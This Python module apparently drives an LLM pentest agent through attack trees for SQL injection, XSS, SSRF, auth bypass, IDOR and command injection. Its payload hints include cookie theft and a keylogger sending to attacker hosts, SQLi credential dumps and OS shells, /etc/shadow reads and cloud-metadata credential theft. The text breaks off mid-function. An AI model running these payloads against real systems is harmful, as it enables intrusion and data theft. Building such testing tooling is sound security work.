"""
Attack Tree Cognitive Architecture — Structured reasoning for security testing.

Replaces ad-hoc LLM decision-making with deterministic attack tree traversal.
Each vulnerability class has a pre-defined tree: DETECT → CONFIRM → EXPLOIT → PROVE IMPACT.
The LLM decides HOW to execute each node (payload selection, parameter choice),
but the tree enforces WHAT to do next (no jumping between vulnerability types mid-investigation).

This is the cognitive architecture upgrade: agents think in structured hypotheses,
not random actions. Based on CheckMate (2025) and Guided Attack Tree Reasoning (2025).
"""

from __future__ import annotations

import logging
import time
import uuid
from dataclasses import dataclass, field
from enum import Enum
from typing import Any, Callable, Dict, List, Optional, Set, Tuple

logger = logging.getLogger(__name__)


# ---------------------------------------------------------------------------
# Core data model
# ---------------------------------------------------------------------------

class NodePhase(str, Enum):
    """Phases of vulnerability investigation."""
    DETECT = "detect"           # Is there a signal this vuln might exist?
    CONFIRM = "confirm"         # Can we prove it's exploitable?
    EXPLOIT = "exploit"         # Can we extract data / achieve impact?
    PROVE_IMPACT = "prove_impact"  # What's the business-level damage?
    BYPASS = "bypass"           # WAF/defense evasion (lateral phase)
    ADAPT = "adapt"             # Try alternative approach after failure


class NodeStatus(str, Enum):
    """Status of a tree node."""
    PENDING = "pending"
    ACTIVE = "active"
    SUCCESS = "success"
    FAILED = "failed"
    SKIPPED = "skipped"
    BLOCKED = "blocked"         # Can't proceed (e.g., WAF, auth required)


class TreeVerdict(str, Enum):
    """Overall verdict for a tree traversal."""
    VULNERABLE = "vulnerable"
    NOT_VULNERABLE = "not_vulnerable"
    INCONCLUSIVE = "inconclusive"
    BLOCKED = "blocked"


@dataclass
class AttackTreeNode:
    """A single step in an attack tree."""
    node_id: str = ""
    phase: str = ""                         # NodePhase value
    title: str = ""                         # Human-readable: "Error-based detection"
    description: str = ""                   # What this node does
    action_type: str = ""                   # "cli_tool", "browser", "analyze"
    tool_hint: str = ""                     # Suggested tool: "sqlmap", "dalfox", etc.
    payload_hints: List[str] = field(default_factory=list)  # Example payloads
    success_indicators: List[str] = field(default_factory=list)  # What success looks like
    failure_indicators: List[str] = field(default_factory=list)  # What failure looks like
    children: List[str] = field(default_factory=list)  # Child node IDs (alternatives)
    requires_parent_success: bool = True    # Must parent succeed for this to run?
    is_alternative: bool = False            # True = try if sibling fails
    status: str = "pending"
    result_data: Dict[str, Any] = field(default_factory=dict)
    attempts: int = 0
    max_attempts: int = 3
    started_at: float = 0.0
    completed_at: float = 0.0

    def __post_init__(self):
        if not self.node_id:
            self.node_id = f"atn-{uuid.uuid4().hex[:8]}"


@dataclass
class AttackTree:
    """A complete attack tree for one vulnerability class on one target."""
    tree_id: str = ""
    vuln_type: str = ""                     # "sqli", "xss_reflected", etc.
    target_endpoint: str = ""               # Specific URL/endpoint
    target_param: str = ""                  # Specific parameter
    root_node: str = ""                     # Root node ID
    nodes: Dict[str, AttackTreeNode] = field(default_factory=dict)
    verdict: str = "inconclusive"           # TreeVerdict
    current_phase: str = "detect"           # Current phase
    current_node: str = ""                  # Currently active node ID
    findings_generated: List[str] = field(default_factory=list)  # Finding IDs produced
    started_at: float = 0.0
    completed_at: float = 0.0
    total_actions: int = 0

    def __post_init__(self):
        if not self.tree_id:
            self.tree_id = f"at-{uuid.uuid4().hex[:8]}"
        if not self.started_at:
            self.started_at = time.time()


# ---------------------------------------------------------------------------
# Attack Tree Templates — the pre-defined trees for each vuln class
# ---------------------------------------------------------------------------

def _build_sqli_tree() -> List[AttackTreeNode]:
    """SQL Injection attack tree."""
    return [
        # DETECT phase — any of these can succeed
        AttackTreeNode(
            node_id="sqli-detect-error",
            phase=NodePhase.DETECT,
            title="Error-based SQLi detection",
            description="Inject single quote and common SQL syntax to trigger error messages",
            action_type="browser",
            payload_hints=["'", "' OR '1'='1", "1' AND '1'='2", "' UNION SELECT NULL--"],
            success_indicators=["SQL syntax", "mysql_", "ORA-", "PG::", "SQLITE_", "unclosed quotation"],
            failure_indicators=["input sanitized", "no change in response", "400 bad request"],
            children=["sqli-detect-boolean", "sqli-detect-time"],
            requires_parent_success=False,
        ),
        AttackTreeNode(
            node_id="sqli-detect-boolean",
            phase=NodePhase.DETECT,
            title="Boolean-based blind SQLi detection",
            description="Compare responses between always-true and always-false conditions",
            action_type="browser",
            payload_hints=["1 AND 1=1", "1 AND 1=2", "' OR '1'='1' --", "' OR '1'='2' --"],
            success_indicators=["response_length_diff > 10", "different content", "true_condition shows data"],
            failure_indicators=["identical responses", "both blocked"],
            children=["sqli-detect-time"],
            requires_parent_success=False,
            is_alternative=True,
        ),
        AttackTreeNode(
            node_id="sqli-detect-time",
            phase=NodePhase.DETECT,
            title="Time-based blind SQLi detection",
            description="Inject SLEEP/WAITFOR/pg_sleep to detect delay-based injection",
            action_type="cli_tool",
            tool_hint="sqlmap",
            payload_hints=["1' AND SLEEP(5)--", "1'; WAITFOR DELAY '0:0:5'--", "1'; SELECT pg_sleep(5)--"],
            success_indicators=["response_time > 4s", "consistent delay on multiple attempts"],
            failure_indicators=["no delay", "timeout on all requests"],
            children=[],
            requires_parent_success=False,
            is_alternative=True,
        ),

        # CONFIRM phase — prove it's actually injectable
        AttackTreeNode(
            node_id="sqli-confirm-version",
            phase=NodePhase.CONFIRM,
            title="Extract database version",
            description="Use confirmed injection point to extract @@version or version()",
            action_type="cli_tool",
            tool_hint="sqlmap",
            payload_hints=["' UNION SELECT @@version--", "' UNION SELECT version()--"],
            success_indicators=["MySQL", "PostgreSQL", "Microsoft SQL Server", "SQLite", "Oracle"],
            failure_indicators=["blocked", "no data returned"],
            children=["sqli-confirm-tables"],
        ),
        AttackTreeNode(
            node_id="sqli-confirm-tables",
            phase=NodePhase.CONFIRM,
            title="Enumerate database tables",
            description="Extract table names from information_schema",
            action_type="cli_tool",
            tool_hint="sqlmap",
            payload_hints=["' UNION SELECT table_name FROM information_schema.tables--"],
            success_indicators=["table names returned", "users", "accounts", "sessions"],
            failure_indicators=["no tables found", "access denied"],
            children=["sqli-exploit-data"],
        ),

        # EXPLOIT phase — extract sensitive data
        AttackTreeNode(
            node_id="sqli-exploit-data",
            phase=NodePhase.EXPLOIT,
            title="Extract sensitive data",
            description="Dump user credentials, PII, or sensitive business data",
            action_type="cli_tool",
            tool_hint="sqlmap",
            payload_hints=["' UNION SELECT username,password FROM users--", "--dump -T users"],
            success_indicators=["credentials extracted", "PII visible", "password hashes"],
            failure_indicators=["access denied", "table empty"],
            children=["sqli-exploit-write", "sqli-exploit-file"],
        ),
        AttackTreeNode(
            node_id="sqli-exploit-write",
            phase=NodePhase.EXPLOIT,
            title="Test write access",
            description="Attempt INSERT/UPDATE to prove write capability",
            action_type="cli_tool",
            tool_hint="sqlmap",
            payload_hints=["'; INSERT INTO users(username) VALUES('vext_test')--"],
            success_indicators=["insert successful", "row affected"],
            failure_indicators=["read-only", "permission denied"],
            children=["sqli-impact-rce"],
            requires_parent_success=False,
        ),
        AttackTreeNode(
            node_id="sqli-exploit-file",
            phase=NodePhase.EXPLOIT,
            title="File system access via SQLi",
            description="Attempt to read/write files through SQL (LOAD_FILE, INTO OUTFILE)",
            action_type="cli_tool",
            tool_hint="sqlmap",
            payload_hints=["' UNION SELECT LOAD_FILE('/etc/passwd')--", "--file-read=/etc/passwd"],
            success_indicators=["file content returned", "root:x:"],
            failure_indicators=["secure_file_priv", "permission denied"],
            children=["sqli-impact-rce"],
            requires_parent_success=False,
        ),

        # PROVE IMPACT phase
        AttackTreeNode(
            node_id="sqli-impact-rce",
            phase=NodePhase.PROVE_IMPACT,
            title="Attempt OS command execution",
            description="Try xp_cmdshell (MSSQL), sys_exec (MySQL UDF), COPY (Postgres)",
            action_type="cli_tool",
            tool_hint="sqlmap",
            payload_hints=["--os-shell", "--os-cmd=id", "xp_cmdshell 'whoami'"],
            success_indicators=["command output", "uid=", "whoami result"],
            failure_indicators=["not available", "disabled", "permission denied"],
            children=[],
            requires_parent_success=False,
        ),
    ]


def _build_xss_tree() -> List[AttackTreeNode]:
    """Cross-Site Scripting attack tree."""
    return [
        # DETECT
        AttackTreeNode(
            node_id="xss-detect-reflected",
            phase=NodePhase.DETECT,
            title="Reflected XSS probe",
            description="Inject unique canary string and check if it appears unencoded in response",
            action_type="browser",
            payload_hints=["<vext123>", "\"onmouseover=alert(1)", "<img src=x>"],
            success_indicators=["canary reflected unencoded", "HTML tags in response body"],
            failure_indicators=["encoded as &lt;", "stripped", "not reflected"],
            children=["xss-detect-dom", "xss-detect-stored"],
        ),
        AttackTreeNode(
            node_id="xss-detect-dom",
            phase=NodePhase.DETECT,
            title="DOM-based XSS probe",
            description="Check for user input flowing into dangerous sinks via JavaScript",
            action_type="browser",
            payload_hints=["#<img src=x onerror=alert(1)>", "javascript:alert(1)"],
            success_indicators=["input in innerHTML", "input in document.write", "input in eval"],
            failure_indicators=["no DOM sinks found", "CSP blocks execution"],
            children=["xss-detect-stored"],
            is_alternative=True,
        ),
        AttackTreeNode(
            node_id="xss-detect-stored",
            phase=NodePhase.DETECT,
            title="Stored XSS probe",
            description="Submit payload via form/API, then check if it renders on other pages",
            action_type="browser",
            payload_hints=["<script>alert('vext')</script>", "<img src=x onerror=alert(1)>"],
            success_indicators=["payload persists on page reload", "payload visible to other users"],
            failure_indicators=["payload sanitized on storage", "not rendered"],
            children=[],
            is_alternative=True,
        ),

        # CONFIRM
        AttackTreeNode(
            node_id="xss-confirm-execute",
            phase=NodePhase.CONFIRM,
            title="Achieve JavaScript execution",
            description="Craft payload that actually executes JS in browser context",
            action_type="browser",
            payload_hints=[
                "<script>document.title='VEXT_XSS'</script>",
                "<img src=x onerror=\"document.title='VEXT_XSS'\">",
                "<svg onload=\"document.title='VEXT_XSS'\">",
            ],
            success_indicators=["document.title changed", "JS executed", "callback received"],
            failure_indicators=["CSP blocked", "sanitized", "no execution"],
            children=["xss-confirm-csp-bypass"],
        ),
        AttackTreeNode(
            node_id="xss-confirm-csp-bypass",
            phase=NodePhase.BYPASS,
            title="CSP bypass attempt",
            description="If CSP blocks execution, try bypass techniques",
            action_type="browser",
            payload_hints=[
                "<script src='https://allowed-cdn.com/evil.js'>",
                "<base href='https://attacker.com'>",
                "<meta http-equiv='Content-Security-Policy' content=''>",
            ],
            success_indicators=["script loaded from allowed source", "CSP bypassed"],
            failure_indicators=["all sources blocked", "strict CSP"],
            children=[],
            requires_parent_success=False,
            is_alternative=True,
        ),

        # EXPLOIT
        AttackTreeNode(
            node_id="xss-exploit-cookie",
            phase=NodePhase.EXPLOIT,
            title="Session hijacking via XSS",
            description="Extract session cookies or tokens via XSS payload",
            action_type="browser",
            payload_hints=[
                "<script>new Image().src='//attacker.com/?c='+document.cookie</script>",
                "<script>fetch('//attacker.com',{method:'POST',body:document.cookie})</script>",
            ],
            success_indicators=["cookie value extracted", "session token captured"],
            failure_indicators=["HttpOnly flag", "SameSite=Strict", "no cookies"],
            children=["xss-exploit-keylog"],
        ),
        AttackTreeNode(
            node_id="xss-exploit-keylog",
            phase=NodePhase.EXPLOIT,
            title="Credential theft via XSS",
            description="Inject keylogger or fake login form to capture credentials",
            action_type="browser",
            payload_hints=[
                "<script>document.onkeypress=function(e){new Image().src='//x.com/?k='+e.key}</script>",
            ],
            success_indicators=["keystrokes captured", "form submission intercepted"],
            failure_indicators=["CSP blocks", "no input fields"],
            children=[],
            is_alternative=True,
        ),

        # PROVE IMPACT
        AttackTreeNode(
            node_id="xss-impact-account-takeover",
            phase=NodePhase.PROVE_IMPACT,
            title="Account takeover demonstration",
            description="Use stolen session/credentials to access victim account",
            action_type="browser",
            payload_hints=["Replay session cookie on authenticated endpoint"],
            success_indicators=["accessed victim's account", "different user context"],
            failure_indicators=["session expired", "IP binding", "2FA required"],
            children=[],
        ),
    ]


def _build_ssrf_tree() -> List[AttackTreeNode]:
    """Server-Side Request Forgery attack tree."""
    return [
        # DETECT
        AttackTreeNode(
            node_id="ssrf-detect-oob",
            phase=NodePhase.DETECT,
            title="Out-of-band SSRF detection",
            description="Supply external URL to see if server makes request",
            action_type="browser",
            payload_hints=["http://burpcollaborator.net", "http://interact.sh/probe"],
            success_indicators=["DNS lookup received", "HTTP request received at callback"],
            failure_indicators=["no callback", "URL not fetched"],
            children=["ssrf-detect-localhost"],
        ),
        AttackTreeNode(
            node_id="ssrf-detect-localhost",
            phase=NodePhase.DETECT,
            title="Localhost/internal SSRF probe",
            description="Request localhost or internal IPs to detect internal access",
            action_type="browser",
            payload_hints=["http://127.0.0.1", "http://localhost", "http://[::1]", "http://0.0.0.0"],
            success_indicators=["different response than external URL", "internal page content"],
            failure_indicators=["blocked", "same response as external"],
            children=[],
            is_alternative=True,
        ),

        # CONFIRM
        AttackTreeNode(
            node_id="ssrf-confirm-internal",
            phase=NodePhase.CONFIRM,
            title="Access internal service",
            description="Reach an internal service that's not externally accessible",
            action_type="browser",
            payload_hints=["http://169.254.169.254/latest/meta-data/", "http://internal-api:8080/health"],
            success_indicators=["metadata returned", "internal service response"],
            failure_indicators=["blocked by allowlist", "timeout"],
            children=["ssrf-confirm-bypass"],
        ),
        AttackTreeNode(
            node_id="ssrf-confirm-bypass",
            phase=NodePhase.BYPASS,
            title="SSRF filter bypass",
            description="Bypass URL validation with encoding tricks",
            action_type="browser",
            payload_hints=[
                "http://2130706433",           # 127.0.0.1 as decimal
                "http://017700000001",         # 127.0.0.1 as octal
                "http://127.0.0.1.nip.io",    # DNS rebinding
                "http://0x7f000001",           # Hex
            ],
            success_indicators=["bypass successful", "internal content returned"],
            failure_indicators=["all representations blocked"],
            children=[],
            is_alternative=True,
        ),

        # EXPLOIT
        AttackTreeNode(
            node_id="ssrf-exploit-metadata",
            phase=NodePhase.EXPLOIT,
            title="Cloud metadata extraction",
            description="Extract IAM credentials from cloud metadata service",
            action_type="browser",
            payload_hints=[
                "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
                "http://169.254.169.254/latest/api/token",  # IMDSv2
                "http://metadata.google.internal/computeMetadata/v1/",
            ],
            success_indicators=["AccessKeyId", "SecretAccessKey", "Token"],
            failure_indicators=["IMDSv2 required", "metadata service disabled"],
            children=["ssrf-exploit-internal-api"],
        ),
        AttackTreeNode(
            node_id="ssrf-exploit-internal-api",
            phase=NodePhase.EXPLOIT,
            title="Internal API exploitation",
            description="Use SSRF to interact with internal APIs (Redis, Elasticsearch, etc.)",
            action_type="browser",
            payload_hints=[
                "http://redis:6379/",
                "http://elasticsearch:9200/_cat/indices",
                "gopher://redis:6379/_KEYS%20*",
            ],
            success_indicators=["internal data returned", "service responded"],
            failure_indicators=["protocol blocked", "service not reachable"],
            children=[],
            is_alternative=True,
        ),

        # PROVE IMPACT
        AttackTreeNode(
            node_id="ssrf-impact-cloud",
            phase=NodePhase.PROVE_IMPACT,
            title="Cloud account compromise",
            description="Use extracted credentials to access cloud resources",
            action_type="cli_tool",
            payload_hints=["aws sts get-caller-identity", "aws s3 ls"],
            success_indicators=["valid AWS session", "S3 buckets listed"],
            failure_indicators=["invalid credentials", "no permissions"],
            children=[],
        ),
    ]


def _build_auth_bypass_tree() -> List[AttackTreeNode]:
    """Authentication Bypass attack tree."""
    return [
        # DETECT
        AttackTreeNode(
            node_id="auth-detect-direct",
            phase=NodePhase.DETECT,
            title="Direct access to protected endpoints",
            description="Try accessing authenticated endpoints without credentials",
            action_type="browser",
            payload_hints=["/admin", "/api/users", "/dashboard", "/api/v1/internal/"],
            success_indicators=["200 OK with content", "admin panel visible", "data returned"],
            failure_indicators=["401", "403", "redirect to login"],
            children=["auth-detect-header", "auth-detect-param"],
        ),
        AttackTreeNode(
            node_id="auth-detect-header",
            phase=NodePhase.DETECT,
            title="Header-based auth bypass",
            description="Try common bypass headers",
            action_type="browser",
            payload_hints=[
                "X-Original-URL: /admin",
                "X-Forwarded-For: 127.0.0.1",
                "X-Custom-IP-Authorization: 127.0.0.1",
            ],
            success_indicators=["status changed from 403 to 200", "different content"],
            failure_indicators=["same 401/403"],
            children=["auth-detect-param"],
            is_alternative=True,
        ),
        AttackTreeNode(
            node_id="auth-detect-param",
            phase=NodePhase.DETECT,
            title="Parameter-based auth bypass",
            description="Try debug/admin parameters that disable auth",
            action_type="browser",
            payload_hints=["?debug=true", "?admin=1", "?role=admin", "&access_level=admin"],
            success_indicators=["elevated access", "debug mode enabled"],
            failure_indicators=["no change", "parameter ignored"],
            children=[],
            is_alternative=True,
        ),

        # CONFIRM
        AttackTreeNode(
            node_id="auth-confirm-access",
            phase=NodePhase.CONFIRM,
            title="Confirm unauthorized access",
            description="Verify that bypass actually grants access to protected functionality",
            action_type="browser",
            payload_hints=["Navigate to multiple protected pages", "Call protected API endpoints"],
            success_indicators=["consistent access to protected resources", "can perform admin actions"],
            failure_indicators=["partial access only", "read-only"],
            children=["auth-exploit-privesc"],
        ),

        # EXPLOIT
        AttackTreeNode(
            node_id="auth-exploit-privesc",
            phase=NodePhase.EXPLOIT,
            title="Privilege escalation",
            description="Escalate from basic access to admin/superuser",
            action_type="browser",
            payload_hints=["Modify user role in profile", "Access user management", "Create admin account"],
            success_indicators=["admin privileges obtained", "can modify other users"],
            failure_indicators=["role change blocked", "insufficient permissions"],
            children=[],
        ),

        # PROVE IMPACT
        AttackTreeNode(
            node_id="auth-impact-takeover",
            phase=NodePhase.PROVE_IMPACT,
            title="Full application takeover",
            description="Demonstrate complete control of the application",
            action_type="browser",
            payload_hints=["Export all user data", "Modify application settings", "Access billing"],
            success_indicators=["full admin control demonstrated", "data export successful"],
            failure_indicators=["limited impact"],
            children=[],
        ),
    ]


def _build_idor_tree() -> List[AttackTreeNode]:
    """Insecure Direct Object Reference attack tree."""
    return [
        AttackTreeNode(
            node_id="idor-detect-enum",
            phase=NodePhase.DETECT,
            title="Object ID enumeration",
            description="Identify predictable IDs in URLs, API responses, or hidden fields",
            action_type="browser",
            payload_hints=["/api/users/1", "/api/users/2", "/api/orders/1000", "/api/orders/1001"],
            success_indicators=["sequential IDs visible", "UUID patterns in responses", "different user data"],
            failure_indicators=["random UUIDs only", "no ID patterns"],
            children=["idor-detect-tamper"],
        ),
        AttackTreeNode(
            node_id="idor-detect-tamper",
            phase=NodePhase.DETECT,
            title="ID tampering test",
            description="Replace your own ID with another user's ID in requests",
            action_type="browser",
            payload_hints=["Change user_id=YOUR_ID to user_id=OTHER_ID", "Swap UUID in path"],
            success_indicators=["other user's data returned", "different profile visible"],
            failure_indicators=["403 forbidden", "own data returned", "not found"],
            children=[],
            is_alternative=True,
        ),
        AttackTreeNode(
            node_id="idor-confirm-data",
            phase=NodePhase.CONFIRM,
            title="Confirm cross-user data access",
            description="Verify you can access another user's data consistently",
            action_type="browser",
            success_indicators=["consistent access to other users", "PII visible"],
            failure_indicators=["intermittent", "only own data"],
            children=["idor-exploit-bulk"],
        ),
        AttackTreeNode(
            node_id="idor-exploit-bulk",
            phase=NodePhase.EXPLOIT,
            title="Bulk data extraction",
            description="Enumerate all accessible objects to demonstrate scale",
            action_type="cli_tool",
            success_indicators=["multiple users' data extracted", "bulk enumeration works"],
            failure_indicators=["rate limited", "only adjacent IDs work"],
            children=[],
        ),
        AttackTreeNode(
            node_id="idor-impact-modify",
            phase=NodePhase.PROVE_IMPACT,
            title="Cross-user modification",
            description="Attempt to modify or delete another user's data",
            action_type="browser",
            payload_hints=["PUT /api/users/OTHER_ID with modified data", "DELETE /api/orders/OTHER_ID"],
            success_indicators=["modification successful", "deletion confirmed"],
            failure_indicators=["read-only IDOR", "write blocked"],
            children=[],
        ),
    ]


def _build_command_injection_tree() -> List[AttackTreeNode]:
    """Command Injection attack tree."""
    return [
        AttackTreeNode(
            node_id="cmdi-detect-basic",
            phase=NodePhase.DETECT,
            title="Basic command injection probe",
            description="Inject command separators to detect execution",
            action_type="browser",
            payload_hints=["; id", "| id", "& id", "`id`", "$(id)", "\nid"],
            success_indicators=["uid=", "command output in response", "extra content"],
            failure_indicators=["input filtered", "no change"],
            children=["cmdi-detect-blind"],
        ),
        AttackTreeNode(
            node_id="cmdi-detect-blind",
            phase=NodePhase.DETECT,
            title="Blind command injection (timing)",
            description="Use sleep/ping to detect blind execution",
            action_type="browser",
            payload_hints=["; sleep 5", "| sleep 5", "& ping -c 5 127.0.0.1 &"],
            success_indicators=["response delayed ~5s", "consistent timing difference"],
            failure_indicators=["no delay", "timeout"],
            children=[],
            is_alternative=True,
        ),
        AttackTreeNode(
            node_id="cmdi-confirm-whoami",
            phase=NodePhase.CONFIRM,
            title="Confirm command execution",
            description="Execute identity commands to confirm execution context",
            action_type="cli_tool",
            tool_hint="commix",
            payload_hints=["; whoami", "; id", "; uname -a"],
            success_indicators=["username returned", "OS info visible"],
            failure_indicators=["blocked"],
            children=["cmdi-exploit-read"],
        ),
        AttackTreeNode(
            node_id="cmdi-exploit-read",
            phase=NodePhase.EXPLOIT,
            title="File system access",
            description="Read sensitive files via command injection",
            action_type="cli_tool",
            tool_hint="commix",
            payload_hints=["; cat /etc/passwd", "; cat /etc/shadow", "; env"],
            success_indicators=["file content returned", "environment variables visible"],
            failure_indicators=["permission denied", "command blocked"],
            children=[],
        ),
        AttackTreeNode(
            node_id="cmdi-impact-reverse",
            phase=NodePhase.PROVE_IMPACT,
            title="Demonstrate full RCE",
            description="Prove arbitrary command execution capability",
            action_type="cli_tool",
            tool_hint="commix",
            payload_hints=["List running processes", "Network configuration", "Write test file"],
            success_indicators=["arbitrary commands execute", "full shell access"],
            failure_indicators=["restricted shell", "limited commands"],
            children=[],
        ),
    ]


# ---------------------------------------------------------------------------
# Tree Registry
# ---------------------------------------------------------------------------

ATTACK_TREE_BUILDERS: Dict[str, Callable[[], List[AttackTreeNode]]] = {
    "sqli": _build_sqli_tree,
    "sqli_blind_boolean": _build_sqli_tree,
    "sqli_time_based": _build_sqli_tree,
    "sqli_second_order": _build_sqli_tree,
    "xss_reflected": _build_xss_tree,
    "xss_stored": _build_xss_tree,
    "xss_dom": _build_xss_tree,
    "ssrf": _build_ssrf_tree,
    "ssrf_basic": _build_ssrf_tree,
    "ssrf_cloud_metadata": _build_ssrf_tree,
    "auth_bypass": _build_auth_bypass_tree,
    "idor": _build_idor_tree,
    "command_injection": _build_command_injection_tree,
}


# ---------------------------------------------------------------------------
# Attack Tree Manager — orchestrates tree traversal per agent
# ---------------------------------------------------------------------------

class AttackTreeManager:
    """
    Manages attack tree traversal for an agent.

    Agents create trees for (vuln_type, endpoint, param) combinations.
    The manager enforces structured investigation: DETECT before CONFIRM,
    CONFIRM before EXPLOIT, etc. The LLM decides HOW to execute each
    node, but the tree decides WHAT to do next.
    """

    def __init__(self):
        self._active_trees: Dict[str, AttackTree] = {}
        self._completed_trees: Dict[str, AttackTree] = {}
        self._commitment_lock: Optional[str] = None  # Currently committed tree
        self._commitment_iterations: int = 0
        self._max_commitment_iterations: int = 15     # Max iterations on one tree before forced pivot

    def create_tree(
        self,
        vuln_type: str,
        target_endpoint: str,
        target_param: str = "",
    ) -> Optional[AttackTree]:
        """
        Create an attack tree for investigating a specific vuln type on a target.

        Returns None if no tree template exists for this vuln type.
        """
        builder = ATTACK_TREE_BUILDERS.get(vuln_type)
        if not builder:
            return None

        # Check for duplicate
        tree_key = f"{vuln_type}:{target_endpoint}:{target_param}"
        if tree_key in self._active_trees or tree_key in self._completed_trees:
            return self._active_trees.get(tree_key)

        # Build nodes
        nodes_list = builder()
        nodes = {n.node_id: n for n in nodes_list}

        tree = AttackTree(
            vuln_type=vuln_type,
            target_endpoint=target_endpoint,
            target_param=target_param,
            root_node=nodes_list[0].node_id if nodes_list else "",
            nodes=nodes,
            current_node=nodes_list[0].node_id if nodes_list else "",
        )

        self._active_trees[tree_key] = tree
        logger.info(
            "AttackTreeManager: created %s tree for %s param=%s (%d nodes)",
            vuln_type, target_endpoint, target_param, len(nodes),
        )
        return tree

    def get_next_action(self) -> Optional[Dict[str, Any]]:
        """
        Get the next action the agent should take based on tree state.

        Returns a structured action directive, or None if no trees need work.
        """
        # If committed to a tree, continue with it
        if self._commitment_lock and self._commitment_lock in self._active_trees:
            tree = self._active_trees[self._commitment_lock]
            action = self._get_tree_action(tree)
            if action:
                self._commitment_iterations += 1
                if self._commitment_iterations >= self._max_commitment_iterations:
                    self._release_commitment()
                return action
            else:
                # Tree is done
                self._complete_tree(self._commitment_lock)
                self._release_commitment()

        # Find highest-priority tree that needs work
        for tree_key, tree in self._active_trees.items():
            action = self._get_tree_action(tree)
            if action:
                self._commitment_lock = tree_key
                self._commitment_iterations = 1
                return action

        return None

    def record_result(
        self,
        tree_id: str,
        node_id: str,
        success: bool,
        result_data: Dict[str, Any] = None,
    ) -> Optional[Dict[str, Any]]:
        """
        Record the result of an action and advance the tree.

        Returns the next action directive, or None if tree is complete.
        """
        tree = None
        tree_key = None
        for key, t in self._active_trees.items():
            if t.tree_id == tree_id:
                tree = t
                tree_key = key
                break

        if not tree or node_id not in tree.nodes:
            return None

        node = tree.nodes[node_id]
        node.status = NodeStatus.SUCCESS if success else NodeStatus.FAILED
        node.result_data = result_data or {}
        node.completed_at = time.time()
        node.attempts += 1
        tree.total_actions += 1

        # Advance the tree
        next_node = self._advance_tree(tree, node, success)
        if next_node:
            tree.current_node = next_node.node_id
            return self._format_action(tree, next_node)
        else:
            # Tree complete — determine verdict
            self._finalize_tree(tree)
            if tree_key:
                self._complete_tree(tree_key)
            return None

    def get_active_tree_context(self, max_chars: int = 2000) -> str:
        """Format active tree state for injection into LLM prompt."""
        if not self._active_trees:
            return ""

        lines = ["=== ACTIVE ATTACK TREES (structured investigation) ==="]
        chars = len(lines[0])

        for tree_key, tree in self._active_trees.items():
            header = f"\n## {tree.vuln_type.upper()} on {tree.target_endpoint}"
            if tree.target_param:
                header += f" param={tree.target_param}"
            header += f" [Phase: {tree.current_phase}]"

            if chars + len(header) > max_chars:
                break
            lines.append(header)
            chars += len(header)

            # Show current node
            if tree.current_node and tree.current_node in tree.nodes:
                current = tree.nodes[tree.current_node]
                status_line = f"  CURRENT: {current.title} ({current.status})"
                lines.append(status_line)
                chars += len(status_line)

                if current.payload_hints:
                    hint = f"  TRY: {current.payload_hints[0]}"
                    lines.append(hint)
                    chars += len(hint)

            # Show completed nodes
            completed = [
                n for n in tree.nodes.values()
                if n.status in (NodeStatus.SUCCESS, NodeStatus.FAILED)
            ]
            for node in completed[-3:]:  # Last 3
                mark = "+" if node.status == NodeStatus.SUCCESS else "x"
                line = f"  [{mark}] {node.title}"
                if chars + len(line) > max_chars:
                    break
                lines.append(line)
                chars += len(line)

        return "\n".join(lines)

    def get_completed_verdicts(self) -> List[Dict[str, Any]]:
        """Get verdicts from completed trees."""
        return [
            {
                "tree_id": tree.tree_id,
                "vuln_type": tree.vuln_type,
                "target": tree.target_endpoint,
                "param": tree.target_param,
                "verdict": tree.verdict,
                "total_actions": tree.total_actions,
                "findings": tree.findings_generated,
            }
            for tree in self._completed_trees.values()
        ]

    def get_stats(self) -> Dict[str, Any]:
        """Get manager statistics."""
        return {
            "active_trees": len(self._active_trees),
            "completed_trees": len(self._completed_trees),
            "committed_to": self._commitment_lock,
            "commitment_iterations": self._commitment_iterations,
            "verdicts": {
                v: sum(1 for t in self._completed_trees.values() if t.verdict == v)
                for v in ["vulnerable", "not_vulnerable", "inconclusive", "blocked"]
            },
        }

    # -----------------------------------------------------------------------
    # Internal tree traversal
    # -----------------------------------------------------------------------

    def _get_tree_action(self, tree: AttackTree) -> Optional[Dict[str, Any]]:
        """Get the next action from a specific tree."""
        if not tree.current_node:
            return None

        node = tree.nodes.get(tree.current_node)
        if not node or node.status in (NodeStatus.SUCCESS, NodeStatus.FAILED):
            # Current node is done — find next
            next_node = self._find_next_node(tree)
            if not next_node:
                return None
            tree.current_node = next_node.node_id
            node = next_node

        if node.status == NodeStatus.PENDING:
            node.status = NodeStatus.ACTIVE
            node.started_at = time.time()

        return self._format_action(tree, node)

    def _advance_tree(self, tree: AttackTree, completed_node: AttackTreeNode, success: bool) -> Optional[AttackTreeNode]:
        """After a node completes, determine what's next."""
        if success:
            # Move to next phase or children
            if completed_node.children:
                # Children are the next steps
                for child_id in completed_node.children:
                    child = tree.nodes.get(child_id)
                    if child and child.status == NodeStatus.PENDING:
                        return child
            # No children — find next node in next phase
            return self._find_next_phase_node(tree, completed_node.phase)
        else:
            # Failed — try alternatives (siblings with is_alternative=True)
            if completed_node.attempts < completed_node.max_attempts:
                # Retry
                completed_node.status = NodeStatus.PENDING
                return completed_node

            # Try alternative nodes in same phase
            for node in tree.nodes.values():
                if (
                    node.phase == completed_node.phase
                    and node.is_alternative
                    and node.status == NodeStatus.PENDING
                ):
                    return node

            # All alternatives exhausted in this phase
            if completed_node.phase == NodePhase.DETECT:
                # Can't detect = not vulnerable (or blocked)
                return None
            else:
                # Skip to next phase or end
                return self._find_next_phase_node(tree, completed_node.phase)

    def _find_next_node(self, tree: AttackTree) -> Optional[AttackTreeNode]:
        """Find the next pending node in the tree."""
        phase_order = [NodePhase.DETECT, NodePhase.CONFIRM, NodePhase.EXPLOIT, NodePhase.PROVE_IMPACT, NodePhase.BYPASS, NodePhase.ADAPT]

        for phase in phase_order:
            for node in tree.nodes.values():
                if node.phase == phase and node.status == NodeStatus.PENDING:
                    # Check if parent requirements are met
                    if node.requires_parent_success:
                        # At least one node in previous phase must have succeeded
                        prev_phase = self._previous_phase(phase)
                        if prev_phase:
                            any_success = any(
                                n.status == NodeStatus.SUCCESS
                                for n in tree.nodes.values()
                                if n.phase == prev_phase
                            )
                            if not any_success:
                                continue
                    return node
        return None

    def _find_next_phase_node(self, tree: AttackTree, current_phase: str) -> Optional[AttackTreeNode]:
        """Find the first pending node in the next phase."""
        phase_order = [NodePhase.DETECT, NodePhase.CONFIRM, NodePhase.EXPLOIT, NodePhase.PROVE_IMPACT]
        try:
            idx = phase_order.index(current_phase)
